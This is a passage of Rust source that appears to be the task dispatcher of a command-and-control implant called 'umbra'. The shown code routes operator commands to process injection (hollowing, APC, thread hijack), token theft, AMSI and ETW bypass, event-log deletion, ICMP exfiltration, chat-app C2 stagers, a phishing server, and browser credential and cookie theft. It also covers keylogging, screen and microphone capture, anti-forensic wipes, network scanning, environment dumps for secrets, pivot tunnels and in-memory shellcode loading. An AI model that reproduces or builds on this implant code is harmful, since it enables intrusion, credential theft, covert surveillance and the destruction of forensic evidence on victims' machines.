                Some(device)
            };
            let seconds = args.u64_or("seconds", 5);
            match crate::senses::microphone(seconds, device.as_deref()) {
                Ok(wav) => {
                    let total = wav.len() as u64;
                    Outcome::ok(wav)
                        .with("format", upk::s("wav"))
                        .with("bytes", upk::u(total))
                        .with("seconds", upk::u(seconds.clamp(1, 120)))
                }
                Err(e) => Outcome::err(1, e),
            }
        }
        // The notifications of a phone are its listener's work.
        "notifications.watch" => {
            Outcome::err(2, "the notifications of the phone need the phone implant")
        }
        // The live eye of a phone is the phone implant's work; the
        // desktop's own screen streams as screen.stream.
        "live.screen" | "ui.stream" => {
            Outcome::err(2, "the live eye of the phone needs the phone implant")
        }
        // The false screen, the databases of the applications and the end
        // of the engagement on a phone are all the work of the phone
        // implant.
        "phish.overlay" | "app.dump" | "anti.forensic" | "evade.suicide" => {
            Outcome::err(2, "the phone implant does this on a phone")
        }
        // ---- anti-forensics -------------------------------------------
        // The surface of the implant, the wipe of the traces and the end
        // of the engagement.  Every one of them says what it could not
        // remove: a wipe that claims a clean machine it did not clean is
        // a lie the operator acts on.
        "wipe.survey" => {
            let findings = crate::forensics::survey(ctx);
            let present = findings.iter().filter(|f| f.present).count() as u64;
            let bytes: u64 = findings.iter().map(|f| f.size).sum();
            // Every report of the wipe is signed: the survey is a report
            // too, and the operator keeps the proof of what was there.
            attested_answer(
                ctx,
                Ok((
                    crate::forensics::survey_report(&findings),
                    vec![
                        ("wipe_artifacts", upk::u(present)),
                        ("wipe_bytes", upk::u(bytes)),
                    ],
                )),
            )
        }
        "wipe.run" => attested_answer(ctx, crate::forensics::wipe(ctx, args)),
        "wipe.verify" => attested_answer(ctx, crate::forensics::verify(ctx, args)),
        "wipe.self" => attested_answer(ctx, crate::forensics::self_destruct(ctx, args)),
        #[cfg(windows)]
        "inject.hollow" => {
            let target = args.u64_or("target", 0) as u32;
            let payload = args.str_or("payload", "");
            attested_answer(
                ctx,
                crate::migrate::hollow(target, payload.as_bytes()).map(|r| (r.text(), vec![])),
            )
        }
        #[cfg(windows)]
        "inject.hijack" => {
            let thread = args.u64_or("thread", 0) as u32;
            let payload = args.str_or("payload", "");
            attested_answer(
                ctx,
                crate::migrate::hijack(thread, payload.as_bytes()).map(|r| (r.text(), vec![])),
            )
        }
        #[cfg(windows)]
        "inject.apc" => {
            let thread = args.u64_or("thread", 0) as u32;
            let payload = args.str_or("payload", "");
            attested_answer(
                ctx,
                crate::migrate::apc(thread, payload.as_bytes()).map(|r| (r.text(), vec![])),
            )
        }
        // ---- process manipulation -------------------------------------------
        #[cfg(windows)]
        "process.suspend" => {
            let pid = args.u64_or("pid", 0) as u32;
            attested_answer(ctx, crate::proc::suspend(pid).map(|s| (s, vec![])))
        }
        #[cfg(windows)]
        "process.resume" => {
            let pid = args.u64_or("pid", 0) as u32;
            attested_answer(ctx, crate::proc::resume(pid).map(|s| (s, vec![])))
        }
        #[cfg(windows)]
        "process.token" => {
            let pid = args.u64_or("pid", 0) as u32;
            attested_answer(ctx, crate::proc::steal_token(pid).map(|s| (s, vec![])))
        }
        "evasion.amsi" => attested_answer(ctx, crate::evasion::amsi_bypass().map(|s| (s, vec![]))),
        "evasion.etw" => attested_answer(ctx, crate::evasion::etw_bypass().map(|s| (s, vec![]))),
        // ---- AI Agent -------------------------------------------------------
        "ai.analyze" => attested_answer(ctx, crate::ai_agent::analyze_task(args)),
        "ai.suggest" => attested_answer(ctx, crate::ai_agent::suggest_task(args)),
        "syscall.resolve" => attested_answer(ctx, crate::syscall::resolve_task(args)),
        "syscall.list" => attested_answer(ctx, crate::syscall::resolve_list_task(args)),
        "syscall.execute" => attested_answer(ctx, crate::syscall::syscall_execute_task(args)),
        "syscall.stub" => attested_answer(ctx, crate::syscall::syscall_stub_task(args)),
        "syscall.cache" => attested_answer(ctx, crate::syscall::syscall_cache_task(args)),
        // ADCS: certificate template vulnerability detection (ESC1-ESC11).
        "adcs.scan" => attested_answer(ctx, crate::adcs::adcs_scan_task(args)),
        "adcs.status" => attested_answer(ctx, crate::adcs::adcs_status_task(args)),
        // EventLog: Windows event log manipulation.
        "eventlog.clear" => attested_answer(ctx, crate::eventlog::eventlog_clear_task(args)),
        "eventlog.clear_all" => {
            attested_answer(ctx, crate::eventlog::eventlog_clear_all_task(args))
        }
        "eventlog.clear_by_source" => {
            attested_answer(ctx, crate::eventlog::eventlog_clear_by_source_task(args))
        }
        "eventlog.clear_before_time" => {
            attested_answer(ctx, crate::eventlog::eventlog_clear_before_time_task(args))
        }
        "eventlog.delete_by_id" => {
            attested_answer(ctx, crate::eventlog::eventlog_delete_by_id_task(args))
        }
        "eventlog.delete_by_ids" => {
            attested_answer(ctx, crate::eventlog::eventlog_delete_by_ids_task(args))
        }
        "eventlog.list" => attested_answer(ctx, crate::eventlog::eventlog_list_task(args)),
        "eventlog.stats" => attested_answer(ctx, crate::eventlog::eventlog_stats_task(args)),
        "eventlog.status" => attested_answer(ctx, crate::eventlog::eventlog_status_task(args)),
        // ICMP Tunnel: ICMP-based data exfiltration.
        "icmp.send" => attested_answer(ctx, crate::icmp_tunnel::icmp_send_task(args)),
        "icmp.recv" => attested_answer(ctx, crate::icmp_tunnel::icmp_recv_task(args)),
        "icmp.status" => attested_answer(ctx, crate::icmp_tunnel::icmp_status_task(args)),
        "icmp.heartbeat" => attested_answer(ctx, crate::icmp_tunnel::icmp_heartbeat(args)),
        "icmp.session" => attested_answer(ctx, crate::icmp_tunnel::icmp_session_task(args)),
        // ---- Cloud & Container Escape ---------------------------------------
        "cloud.scan" => attested_answer(ctx, crate::cloud_escape::cloud_scan_task(args)),
        "cloud.metadata" => attested_answer(ctx, crate::cloud_escape::cloud_metadata_task(args)),
        "cicd.supplychain" => {
            attested_answer(ctx, crate::cloud_escape::cicd_supplychain_task(args))
        }
        "container.escape" => {
            attested_answer(ctx, crate::cloud_escape::container_escape_task(args))
        }
        // ---- LOTL / Phishing C2 ---------------------------------------------
        "lotl.slack" => attested_answer(ctx, crate::lotl_stager::lotl_slack(args)),
        "lotl.discord" => attested_answer(ctx, crate::lotl_stager::lotl_discord(args)),
        "lotl.telegram" => attested_answer(ctx, crate::lotl_stager::lotl_telegram(args)),
        "lotl.status" => attested_answer(ctx, crate::lotl_stager::lotl_status(args)),
        "lotl.beacon" => attested_answer(ctx, crate::lotl_stager::lotl_beacon_task(args)),
        "lotl.rotate" => attested_answer(ctx, crate::lotl_stager::lotl_rotate_task(args)),
        "phish.server" => attested_answer(ctx, crate::lotl_stager::phish_server(args)),
        // ---- Hardware Payload -----------------------------------------------
        "hardware.ducky" => attested_answer(ctx, crate::hardware_payload::hardware_ducky(args)),
        "hardware.wifipineapple" => {
            attested_answer(ctx, crate::hardware_payload::hardware_wifipineapple(args))
        }
        "hardware.generate" => {
            attested_answer(ctx, crate::hardware_payload::hardware_generate(args))
        }
        "hardware.compile" => {
            attested_answer(ctx, crate::hardware_payload::hardware_compile_task(args))
        }
        "hardware.obfuscate" => {
            attested_answer(ctx, crate::hardware_payload::hardware_obfuscate_task(args))
        }
        "forensics.report" => attested_answer(ctx, crate::forensics::surface(ctx, args)),
        "forensics.timeline" => attested_answer(ctx, crate::forensics::timeline(ctx, args)),
        "decommission" => attested_answer(ctx, crate::forensics::decommission(ctx, args)),
        "wipe.deadman" => attested_answer(ctx, crate::forensics::deadman_arm(ctx, args)),
        "wipe.deadman.status" => attested_answer(ctx, crate::forensics::deadman_status(ctx, args)),
        "wipe.deadman.trigger" => {
            attested_answer(ctx, crate::forensics::deadman_trigger(ctx, args))
        }
        "wipe.all" => attested_answer(ctx, crate::forensics::wipe_all(ctx, args)),
        // The hunt: the indicators of the team, looked for on this host.
        // The hunt never changes the host: it reads, it reports, and the
        // operator decides what to do with what it found.  The report is
        // signed like every other report of the engagement: a hunt that
        // goes into the evidence file is a hunt that has to be provable.
        "hunt.scan" => attested_answer(ctx, crate::hunt::scan(args)),
        // The tripwires of the engagement: a small file with a secret in
        // it, planted where nothing of the engagement belongs, and the
        // look that says whether it is still as it was planted.  The
        // answer is signed like every other report: a check that goes
        // into the evidence file has to be provable.
        "canary.plant" => attested_answer(ctx, crate::canary::plant(args)),
        "canary.check" => attested_answer(ctx, crate::canary::check(args)),
        "baseline.look" => attested_answer(ctx, crate::baseline::look(args)),
        // The senses of the desktop: the window table, the clipboard, the
        // screen in motion, the wireless networks, the browsers, the
        // security software, the USB keys and the memory of a process.
        "window.list" => match crate::senses::window_list() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "clipboard.watch" => match crate::senses::clipboard_watch(
            &args.str_or("action", "status"),
            args.u64_or("interval_ms", 1000),
        ) {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "screen.stream" => match crate::senses::screen_stream(
            args.u64_or("frames", 5) as usize,
            args.u64_or("fps", 1) as u32,
        ) {
            Ok(frames) => {
                let total = frames.len() as u64;
                let mut outcome =
                    Outcome::ok(format!("screen.stream: {total} frames\n").into_bytes());
                outcome.chunks = frames;
                outcome.with("frames", upk::u(total))
            }
            Err(e) => Outcome::err(1, e),
        },
        "wifi.profiles" => match crate::senses::wifi_profiles() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "browser.creds" => {
            match crate::senses::browser_creds(true, args.bool_or("cookies", false)) {
                Ok((text, entries)) => {
                    let raw = args.bool_or("raw", false);
                    let values: Vec<Value> =
                        entries.iter().map(|entry| entry.to_value(raw)).collect();
                    let total = entries.len() as u64;
                    Outcome::ok(text.into_bytes())
                        .with("creds", upk::arr(values))
                        .with("creds_total", upk::u(total))
                }
                Err(e) => Outcome::err(1, e),
            }
        }
        "browser.cookies" => match crate::senses::browser_creds(false, true) {
            Ok((text, entries)) => {
                let raw = args.bool_or("raw", false);
                let values: Vec<Value> = entries.iter().map(|entry| entry.to_value(raw)).collect();
                let total = entries.len() as u64;
                Outcome::ok(text.into_bytes())
                    .with("creds", upk::arr(values))
                    .with("creds_total", upk::u(total))
            }
            Err(e) => Outcome::err(1, e),
        },
        "av.survey" => match crate::senses::av_survey() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "usb.history" => match crate::senses::usb_history() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "proc.memory" => match crate::senses::proc_memory(args.u64_or("pid", 0) as u32) {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "hygiene.process" => match crate::hygiene::process(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        "update" => match crate::install::update(&args) {
            Ok(report) => Outcome::ok(report.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },

        // ---- the operator's own desktop ---------------------------------
        "registry" => match crate::registry::read(&args) {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "screenshot" => match crate::desktop::screen_with_format() {
            // The format is the one the platform's capture actually
            // produced (bmp on Windows, png on macOS, the answering
            // tool's format on Linux): the operator is never told one
            // format and handed another's bytes.
            Ok((data, format)) => Outcome::ok(data).with("format", upk::s(format)),
            Err(e) => Outcome::err(1, e),
        },
        "clipboard" => match crate::desktop::clipboard() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        // The key logger is started by the beacon itself: it streams the
        // keys while it runs, exactly like an interactive session does.
        "keylog" => Outcome::err(2, "the key logger is started by the beacon itself"),
        "keylog.file" => Outcome::err(2, "the key logger is started by the beacon itself"),

        // ---- files and the network --------------------------------------
        "triage" => {
            let path = args.str_or("path", "");
            match crate::triage::triage(&path) {
                Ok(out) => Outcome::ok(out.into_bytes()),
                Err(e) => Outcome::err(1, e),
            }
        }
        "find" => {
            let root = args.str_or("path", ".");
            let name = args.str_or("name", "");
            let content = args.str_or("content", "");
            let max = args.u64_or("max", 500) as usize;
            match crate::triage::find(&root, &name, &content, max) {
                Ok(out) => Outcome::ok(out.into_bytes()),
                Err(e) => Outcome::err(1, e),
            }
        }
        "netinfo" => Outcome::ok(crate::netinfo::report().into_bytes()),

        // ---- network reach and the local environment --------------------
        "scan" => {
            // Which hosts answer: the first step of a lateral move.
            let target = args.str_or("host", "");
            let ports = args.str_or("ports", "22,80,443");
            let timeout = args.u64_or("timeout_ms", 800).min(10_000);
            let max_hosts = args.u64_or("max_hosts", 256).min(4096) as usize;
            scan(&target, &ports, timeout, max_hosts)
        }
        "resolve" => {
            // Where a name points: the addresses, nothing else.
            let host = args.str_or("host", "");
            let port = args.u64_or("port", 0);
            resolve(&host, port)
        }
        "env" => {
            // The environment the implant runs in.  It often holds the
            // paths and the credentials the operator is looking for.
            let filter = args.str_or("filter", "");
            env_report(&filter)
        }
        "touch" => {
            // Create the file if it is missing and stamp it with the time.
            let path = args.str_or("path", "");
            touch(&path)
        }

        // ---- interactive sessions ---------------------------------------
        // `session.open` is handled by the beacon itself: the session has to
        // outlive the task that opened it, so the beacon keeps the stream
        // and sends the output as it arrives.
        // `session.open` is started by the beacon itself: the session has to
        // outlive the task that opened it.
        "session.open" => Outcome::err(2, "the session is started by the beacon itself"),
        "session.input" => {
            let id = args.str_or("session", "");
            match crate::sessions::input(&id, &arg_bytes(args, "data")) {
                Ok(()) => Outcome::ok(Vec::new()).with("session", upk::s(&id)),
                Err(e) => Outcome::err(1, e),
            }
        }
        "session.close" => {
            let id = args.str_or("session", "");
            match crate::sessions::close(&id) {
                Ok(()) => Outcome::ok(Vec::new()).with("session", upk::s(&id)),
                Err(e) => Outcome::err(1, e),
            }
        }

        // ---- layer-3 tunnel ---------------------------------------------
        "vpn" => start_vpn(ctx, args),

        other => Outcome::err(2, format!("unknown task kind {other:?}")),
    }
}

/// The reconnaissance report.
///
/// It is the host facts, the environment findings (a debugger, a sandbox) and
/// the domain edges, in that order: from "where am I" to "who else is here".
fn recon_report() -> String {
    let mut out = String::new();
    out.push_str(&sysinfo::report());
    out.push_str(&crate::evade::report());
    out.push_str(&crate::domain::report());
    out
}

/// Scan a range of hosts for open ports.
///
/// The scan is a plain TCP connect: the beacon opens a socket to every
/// address and reports the ones that answered.  No banner is read, so the
/// scan stays fast and does not poke at the services it finds.
fn scan(target: &str, ports: &str, timeout_ms: u64, max_hosts: usize) -> Outcome {
    if target.is_empty() {
        return Outcome::err(1, "scan requires args.host");
    }
    let hosts = match expand_target(target, max_hosts) {
        Ok(h) => h,
        Err(e) => return Outcome::err(1, e),
    };
    let port_list = match parse_ports(ports, 256) {
        Ok(p) => p,
        Err(e) => return Outcome::err(1, e),
    };
    let mut probes: Vec<(std::net::IpAddr, u16)> =
        Vec::with_capacity(hosts.len() * port_list.len());
    for host in &hosts {
        for port in &port_list {
            probes.push((*host, *port));
        }
    }
    let total = probes.len();
    let timeout = Duration::from_millis(timeout_ms.max(1));
    let next = std::sync::atomic::AtomicUsize::new(0);
    let found: std::sync::Mutex<Vec<(std::net::IpAddr, u16)>> = std::sync::Mutex::new(Vec::new());
    // A scan is a fan-out: a handful of threads keeps it quick without
    // opening hundreds of connections from one host at the same time.
    let workers = std::cmp::min(16, std::cmp::max(1, total));
    thread::scope(|scope| {
        for _ in 0..workers {
            scope.spawn(|| loop {
                let idx = next.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                if idx >= total {
                    break;
                }
                let (ip, port) = probes[idx];
                let addr = std::net::SocketAddr::new(ip, port);
                if std::net::TcpStream::connect_timeout(&addr, timeout).is_ok() {
                    if let Ok(mut guard) = found.lock() {
                        guard.push((ip, port));
                    }
                }
            });
        }
    });
    let mut open = match found.lock() {
        Ok(guard) => guard.clone(),
        Err(_) => Vec::new(),
    };
    open.sort();
    let mut out = String::new();
    for (ip, port) in &open {
        out.push_str(&format!("{} open\n", host_port(ip, *port)));
    }
    out.push_str(&format!(
        "{} open of {} probes ({} hosts x {} ports)\n",
        open.len(),
        total,
        hosts.len(),
        port_list.len()
    ));
    Outcome::ok(out.into_bytes())
        .with("open", upk::u(open.len() as u64))
        .with("probes", upk::u(total as u64))
}

/// The address of a host and a port.
///
/// An IPv6 literal needs brackets: "::1" and 80 become "[::1]:80".
fn host_port(ip: &std::net::IpAddr, port: u16) -> String {
    match ip {
        std::net::IpAddr::V4(v4) => format!("{v4}:{port}"),
        std::net::IpAddr::V6(v6) => format!("[{v6}]:{port}"),
    }
}

/// Expand a scan target into the addresses the scan walks.
///
/// The target is one address or a CIDR block, in IPv4 or in IPv6.  The
/// expansion is done by hand -- no dependency -- and the number of
/// addresses is capped, so a /8 or a /64 cannot turn into millions of
/// connect attempts.
fn expand_target(target: &str, cap: usize) -> Result<Vec<std::net::IpAddr>, String> {
    let (addr_part, bits_part) = match target.split_once('/') {
        Some((a, b)) => (a, Some(b)),
        None => (target, None),
    };
    // An IPv6 literal has colons in it: the block is walked in 128 bits.
    if addr_part.contains(':') {
        return expand_target_v6(addr_part, bits_part, target, cap);
    }
    let base = match addr_part.parse::<std::net::Ipv4Addr>() {
        Ok(ip) => u32::from(ip),
        Err(e) => return Err(format!("scan {addr_part}: {e}")),
    };
    let bits: u32 = match bits_part {
        Some(b) => match b.parse::<u32>() {
            Ok(v) if v <= 32 => v,
            Ok(_) => return Err(format!("scan {target}: the prefix length is out of range")),
            Err(e) => return Err(format!("scan {target}: {e}")),
        },
        None => 32,
    };
    let mask: u32 = if bits == 0 {
        0
    } else {
        u32::MAX << (32 - bits)
    };
    let network = base & mask;
    let total: u64 = 1u64 << (32 - bits);
    let count = std::cmp::min(total, std::cmp::max(1, cap) as u64) as usize;
    let mut out = Vec::with_capacity(count);
    for i in 0..count {
        out.push(std::net::IpAddr::V4(std::net::Ipv4Addr::from(
            network.wrapping_add(i as u32),
        )));
    }
    Ok(out)
}

/// Expand an IPv6 target into the addresses the scan walks.
///
/// The block is walked in 128 bits and the number of addresses is capped,
/// so a /64 does not turn into eighteen quintillion connect attempts.
fn expand_target_v6(
    addr_part: &str,
    bits_part: Option<&str>,
    target: &str,
    cap: usize,
) -> Result<Vec<std::net::IpAddr>, String> {
    let base = match addr_part.parse::<std::net::Ipv6Addr>() {
        Ok(ip) => u128::from(ip),
        Err(e) => return Err(format!("scan {addr_part}: {e}")),
    };
    let bits: u32 = match bits_part {
        Some(b) => match b.parse::<u32>() {
            Ok(v) if v <= 128 => v,
            Ok(_) => return Err(format!("scan {target}: the prefix length is out of range")),
            Err(e) => return Err(format!("scan {target}: {e}")),
        },
        None => 128,
    };
    let mask: u128 = if bits == 0 {
        0
    } else {
        u128::MAX << (128 - bits)
    };
    let network = base & mask;
    let total: u128 = 1u128 << (128 - bits);
    let count = std::cmp::min(total, std::cmp::max(1, cap) as u128) as usize;
    let mut out = Vec::with_capacity(count);
    for i in 0..count {
        out.push(std::net::IpAddr::V6(std::net::Ipv6Addr::from(
            network.wrapping_add(i as u128),
        )));
    }
    Ok(out)
}

/// Parse a port list: "80", "80,443" or "8000-8100".
fn parse_ports(spec: &str, cap: usize) -> Result<Vec<u16>, String> {
    let mut out: Vec<u16> = Vec::new();
    for part in spec.split(',') {
        let part = part.trim();
        if part.is_empty() {
            continue;
        }
        if let Some((lo, hi)) = part.split_once('-') {
            let low: u32 = match lo.trim().parse() {
                Ok(v) => v,
                Err(e) => return Err(format!("scan: bad port range {part}: {e}")),
            };
            let high: u32 = match hi.trim().parse() {
                Ok(v) => v,
                Err(e) => return Err(format!("scan: bad port range {part}: {e}")),
            };
            if high < low || high > 65535 {
                return Err(format!("scan: bad port range {part}"));
            }
            let mut port = low;
            while port <= high {
                out.push(port as u16);
                if out.len() >= cap {
                    return Ok(out);
                }
                port += 1;
            }
        } else {
            let port: u32 = match part.parse() {
                Ok(v) => v,
                Err(e) => return Err(format!("scan: bad port {part}: {e}")),
            };
            if port > 65535 {
                return Err(format!("scan: bad port {part}"));
            }
            out.push(port as u16);
        }
    }
    if out.is_empty() {
        return Err("scan: no ports".to_string());
    }
    out.truncate(cap);
    Ok(out)
}

/// Resolve a name into the addresses it points at.
///
/// The operator asks "where does this name live" before opening a connection
/// to it, so the answer is the address list and nothing else.
fn resolve(host: &str, port: u64) -> Outcome {
    use std::net::ToSocketAddrs;
    if host.is_empty() {
        return Outcome::err(1, "resolve requires args.host");
    }
    let port = port.min(65535) as u16;
    let addrs = match (host, port).to_socket_addrs() {
        Ok(a) => a,
        Err(e) => return Outcome::err(1, format!("resolve {host}: {e}")),
    };
    let mut out = String::new();
    let mut count = 0u64;
    for addr in addrs {
        if port == 0 {
            out.push_str(&format!("{}\n", addr.ip()));
        } else {
            out.push_str(&format!("{addr}\n"));
        }
        count += 1;
    }
    if count == 0 {
        return Outcome::err(1, format!("resolve {host}: no addresses"));
    }
    Outcome::ok(out.into_bytes()).with("count", upk::u(count))
}

/// The environment of the implant, sorted by name.
///
/// The filter keeps the interesting variables in reach: "PATH", "TOKEN",
/// "KEY" -- whatever the operator is hunting for.
fn env_report(filter: &str) -> Outcome {
    let needle = filter.to_lowercase();
    let mut vars: Vec<(String, String)> = std::env::vars().collect();
    vars.sort();
    let mut out = String::new();
    let mut count = 0u64;
    for (key, value) in vars {
        if !needle.is_empty() && !key.to_lowercase().contains(&needle) {
            continue;
        }
        out.push_str(&format!("{key}={value}\n"));
        count += 1;
    }
    Outcome::ok(out.into_bytes()).with("count", upk::u(count))
}

/// Create the file if it is missing and stamp it with the current time.
///
/// The contract is the one of the POSIX `touch`: the file exists afterwards
/// and its timestamps are "now".
fn touch(path: &str) -> Outcome {
    use std::fs::{FileTimes, OpenOptions};
    use std::time::SystemTime;
    if path.is_empty() {
        return Outcome::err(1, "touch requires args.path");
    }
    let existed = std::path::Path::new(path).exists();
    let file = match OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(false)
        .open(path)
    {
        Ok(f) => f,
        Err(e) => return Outcome::err(1, format!("touch {path}: {e}")),
    };
    let now = SystemTime::now();
    let times = FileTimes::new().set_accessed(now).set_modified(now);
    if let Err(e) = file.set_times(times) {
        return Outcome::err(1, format!("touch {path}: {e}"));
    }
    let size = file.metadata().map(|m| m.len()).unwrap_or(0);
    let verb = if existed { "touched" } else { "created" };
    Outcome::ok(format!("{verb} {path} ({size} bytes)\n").into_bytes()).with("size", upk::u(size))
}

/// The permission bits of a path, the way `ls -l` shows them.
#[cfg(unix)]
fn mode_of(path: &std::path::Path) -> String {
    use std::os::unix::fs::PermissionsExt;
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(_) => return "---------".to_string(),
    };
    let mode = meta.permissions().mode();
    // The nine bits of the mode, in the order `ls -l` shows them.
    let bits = [
        (0o400, 'r'),
        (0o200, 'w'),
        (0o100, 'x'),
        (0o040, 'r'),
        (0o020, 'w'),
        (0o010, 'x'),
        (0o004, 'r'),
        (0o002, 'w'),
        (0o001, 'x'),
    ];
    let mut out = String::new();
    for (bit, letter) in bits {
        out.push(if mode & bit != 0 { letter } else { '-' });
    }
    out
}

/// The permission bits of a path, the way `ls -l` shows them.
#[cfg(not(unix))]
fn mode_of(_path: &std::path::Path) -> String {
    "---------".to_string()
}

/// Open a pivot callback session.
///
/// The callback runs in the background: the beacon must keep beaconing while
/// the tunnel is open, so the task only reports that the session was started.
fn open_tunnel(ctx: &Context, args: &Value) -> Outcome {
    let stream = args.str_or("stream", "");
    if stream.is_empty() {
        return Outcome::err(1, "tunnel requires args.stream");
    }
    let context = ctx.clone();
    let id = stream.clone();
    thread::spawn(move || {
        loop {
            let result = crate::tunnel::open_callback(
                &context.server,
                &context.psk,
                &context.agent_id,
                &id,
                context.verbose,
            );
            match result {
                Ok(()) => {}
                Err(e) => {
                    if context.verbose {
                        eprintln!("[umbra] tunnel callback failed: {e}");
                    }
                }
            }
            // Back off before reconnecting: the server asked for this
            // session, so it is worth retrying, but not in a tight loop.
            thread::sleep(Duration::from_secs(15));
        }
    });
    Outcome::ok(format!("tunnel session {stream} opened\n").into_bytes())
        .with("stream", upk::s(&stream))
}

/// Open or listen for a peer-to-peer pivot link.
fn peer_link(ctx: &Context, args: &Value) -> Outcome {
    let action = args.str_or("action", "connect");
    let host = args.str_or("host", "");
    let port = args.u64_or("port", 0);
    let context = ctx.clone();
    match action.as_str() {
        "listen" => {
            let bind = if host.is_empty() {
                format!("0.0.0.0:{}", port)
            } else {
                crate::config::host_port(&host, port as u16)
            };
            // The listener thread owns one copy of the address and the
            // report below needs another: they are two different owners of
            // the same string, not a redundant clone.
            let bind_for_thread = bind.clone();
            thread::spawn(move || {
                if let Err(e) = crate::tunnel::listen_peer(
                    &bind_for_thread,
                    &context.psk,
                    &context.agent_id,
                    context.verbose,
                ) {
                    if context.verbose {
                        eprintln!("[umbra] p2p listener failed: {e}");
                    }
                }
            });
            Outcome::ok(format!("p2p listener on {bind}\n").into_bytes())
                .with("bind", upk::s(&bind))
        }
        "connect" | "" => {
            if host.is_empty() || port == 0 {
                return Outcome::err(1, "p2p requires args.host and args.port");
            }
            // The thread takes a copy of the address: the report of the
            // task still needs the original one.
            let target = host.clone();
            thread::spawn(move || loop {
                let result = crate::tunnel::connect_peer(
                    &target,
                    port as u16,
                    &context.psk,
                    &context.agent_id,
                    context.verbose,
                );
                if context.verbose {
                    match result {
                        Ok(()) => {}
                        Err(e) => eprintln!("[umbra] p2p link failed: {e}"),
                    }
                }
                thread::sleep(Duration::from_secs(15));
            });
            Outcome::ok(format!("p2p link to {host}:{port} opened\n").into_bytes())
                .with("host", upk::s(&host))
                .with("port", upk::u(port))
        }
        // A pivot whose client half is a named pipe: the listener created
        // `\\.\pipe\<name>` on this host and the beacon dials it.  No port
        // is opened, so there is nothing for a scan of the host to find and no
        // rule for a firewall to match.
        "pipe" => {
            let name = args.str_or("name", "");
            if name.is_empty() {
                return Outcome::err(1, "p2p pipe requires args.name");
            }
            match crate::pipe::pipe_path(&name) {
                Ok(path) => {
                    if !cfg!(windows) {
                        // The report is the feature: saying "opened" on a host
                        // that has no pipe object namespace is the failure this
                        // arm exists to avoid.
                        return Outcome::err(1, format!("{path}: {}", crate::pipe::UNSUPPORTED));
                    }
                    let pipe_for_thread = name.clone();
                    thread::spawn(move || loop {
                        let result = crate::tunnel::connect_pipe(
                            &pipe_for_thread,
                            &context.psk,
                            &context.agent_id,
                            context.verbose,
                        );
                        if context.verbose {
                            if let Err(e) = result {
                                eprintln!("[umbra] pipe pivot failed: {e}");
                            }
                        }
                        thread::sleep(Duration::from_secs(15));
                    });
                    Outcome::ok(format!("p2p pipe {path} opened\n").into_bytes())
                        .with("pipe", upk::s(&path))
                        .with("kind", upk::s("pipe"))
                }
                Err(e) => Outcome::err(1, e),
            }
        }
        other => Outcome::err(1, format!("unknown p2p action {other:?}")),
    }
}

/// Run a module in memory.
///
/// The manifest says what the module is, and the format in the manifest says
/// which loader runs it: a COFF object, a PE image, a piece of shellcode, a
/// webassembly module or a script. A module without a format is guessed
/// from its first bytes, which is what the framework did before the manifest
/// existed.
fn run_module(args: &Value) -> Outcome {
    run_module_as(args, None)
}

/// Run a module in memory with a known format.
///
/// The task kinds "wasm", "script" and "shellcode" name the loader
/// themselves, so the format of the manifest does not have to.
fn run_module_as(args: &Value, forced: Option<&str>) -> Outcome {
    let name = args.str_or("name", "module");
    let data = args.bin_or("data", b"");
    if data.is_empty() {
        return Outcome::err(1, "the module is empty");
    }
    // The manifest says what the module is, what it needs from the host
    // and what it takes.  A module without one is not run: the operator
    // would have no way of knowing what it does.
    let manifest = match args.get("manifest") {
        Some(value) => match crate::manifest::parse(value) {
            Ok(manifest) => manifest,
            Err(e) => return Outcome::err(1, format!("the manifest of the module: {e}")),
        },
        None => return Outcome::err(1, "the module has no manifest"),
    };
    // The capabilities of this implant.  A module that needs something
    // the host cannot do is refused here, not on the target.
    let host = capabilities();
    let missing = crate::manifest::missing(&manifest, &host);
    if !missing.is_empty() {
        return Outcome::err(
            1,
            format!(
                "the module needs what this implant cannot do: {}",
                missing.join(", ")
            ),
        );
    }
    // The arguments are checked against the schema of the manifest: a
    // missing argument or a value of the wrong kind stops the module
    // before it runs.
    let module_args_value = args.get("args").unwrap_or(&Value::Null);
    if let Err(e) = crate::manifest::check_args(&manifest, module_args_value) {
        return Outcome::err(1, e);
    }
    let module_args = crate::bof::parse_args(module_args_value);
    // The module image lives in a guard: it has served its purpose when
    // this function returns, and the bytes are wiped on every path out of
    // it, including the one where the module failed to load.
    let data = crate::crypto::Zeroizing::new(data);
    let format = match forced {
        Some(format) => format.to_string(),
        None => module_format(&manifest, &data),
    };
    let caps: Vec<&str> = manifest.caps.iter().map(|cap| cap.as_str()).collect();
    let result = match format.as_str() {
        "coff" | "bof" | "object" | "beacon-object-file" => crate::bof::run(&data, &module_args)
            .map(|loaded| crate::post::Outcome {
                report: format!("module {name} returned {}", loaded.code),
                material: loaded.output,
            }),
        "pe" | "mz" | "exe" | "dll" => crate::post::reflective_load(&data),
        "shellcode" | "sc" => {
            let encoded = crate::upk::encode(module_args_value).unwrap_or_default();
            crate::shellcode::run(&data, &encoded).map(|loaded| crate::post::Outcome {
                report: format!("module {name} returned {}", loaded.code),
                material: loaded.out,
            })
        }
        "wasm" | "webassembly" => {
            let key = module_key(&manifest, module_args_value);
            crate::wasm::run(&data, &caps, &key).map(|loaded| crate::post::Outcome {
                report: format!("module {name} returned {}", loaded.code),
                material: loaded.out,
            })
        }
        "script" | "umbra-script" => {
            let source = String::from_utf8_lossy(&data).to_string();
            let arguments = module_arguments(&manifest, module_args_value);
            crate::script::run(&source, &caps, &arguments).map(|loaded| crate::post::Outcome {
                report: format!("module {name} returned {}", loaded.code),
                material: loaded.out,
            })
        }
